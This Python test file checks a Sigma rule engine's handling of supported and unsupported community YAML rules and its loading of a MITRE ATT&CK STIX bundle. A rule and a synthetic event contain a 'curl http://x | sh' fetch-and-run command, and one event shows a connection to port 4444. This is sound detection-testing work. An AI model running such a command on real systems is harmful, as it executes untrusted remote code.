"""Tests for community YAML Sigma rules, supported/unsupported tracking, and MITRE ATT&CK STIX ingestion."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from analysis.reconstruct import MITRE_TECHNIQUES, load_attack_stix  # noqa: E402
from detection.sigma_engine import evaluate_community_rules  # noqa: E402


class TestSigmaYamlAndAttackStix(unittest.TestCase):
    def test_community_yaml_sigma_supported_and_unsupported_features(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            td = Path(tmpdir)
            (td / "ok_linux_shell.yml").write_text(
                "title: Curl pipe sh\n"
                "id: comm-001\n"
                "level: high\n"
                "logsource:\n"
                "  product: linux\n"
                "  category: process_creation\n"
                "detection:\n"
                "  selection_img:\n"
                "    Image|endswith: '/sh'\n"
                "  selection_cmd:\n"
                "    CommandLine|contains|all:\n"
                "      - 'curl '\n"
                "      - '| sh'\n"
                "  condition: 1 of selection_*\n",
                encoding="utf-8",
            )
            (td / "bad_timeframe.yml").write_text(
                "title: Auth brute aggregation\n"
                "id: comm-bad-1\n"
                "detection:\n"
                "  selection:\n"
                "    CommandLine|contains: ssh\n"
                "  timeframe: 5m\n"
                "  condition: selection | count() > 5\n",
                encoding="utf-8",
            )
            (td / "ok_cidr.yml").write_text(
                "title: Private subnet outbound\n"
                "id: comm-cidr-1\n"
                "level: medium\n"
                "detection:\n"
                "  selection:\n"
                "    DestinationIp|cidr: '10.0.0.0/8'\n"
                "  condition: selection\n",
                encoding="utf-8",
            )
            (td / "bad_windash.yml").write_text(
                "title: Windash rule\n"
                "id: comm-bad-2\n"
                "detection:\n"
                "  selection:\n"
                "    CommandLine|windash: '-exec'\n"
                "  condition: selection\n",
                encoding="utf-8",
            )

            events = [
                {"exe_path": "/bin/sh", "cmdline": "sh -c 'curl http://x | sh'", "_artifact_path": "volatile/processes.jsonl"},
                {"remote_addr": "10.20.30.40", "remote_port": 4444, "_artifact_path": "volatile/sockets.jsonl"},
            ]
            res = evaluate_community_rules(events, td)
            self.assertEqual(res["supported_loaded"], 2)
            self.assertEqual(res["unsupported_count"], 2)
            self.assertEqual({f["id"] for f in res["findings"]}, {"comm-001", "comm-cidr-1"})

    def test_load_attack_stix_bundle(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            stix_path = Path(tmpdir) / "enterprise-attack.json"
            stix_path.write_text(
                json.dumps({
                    "type": "bundle",
                    "id": "bundle--stix-test",
                    "objects": [
                        {
                            "type": "attack-pattern",
                            "id": "attack-pattern--test-1",
                            "name": "Unix Shell",
                            "x_mitre_platforms": ["Linux", "macOS"],
                            "kill_chain_phases": [{"kill_chain_name": "mitre-attack", "phase_name": "execution"}],
                            "external_references": [{"source_name": "mitre-attack", "external_id": "T1059.004"}],
                        },
                        {
                            "type": "attack-pattern",
                            "id": "attack-pattern--revoked",
                            "name": "Old Technique",
                            "revoked": True,
                            "external_references": [{"source_name": "mitre-attack", "external_id": "T9999"}],
                        },
                    ],
                }),
                encoding="utf-8",
            )
            stats = load_attack_stix(stix_path)
            self.assertEqual(stats["techniques_loaded"], 1)
            self.assertEqual(stats["linux_techniques_count"], 1)
            self.assertIn("T1059.004", MITRE_TECHNIQUES)
            self.assertNotIn("T9999", MITRE_TECHNIQUES)


if __name__ == "__main__":
    unittest.main(verbosity=2)
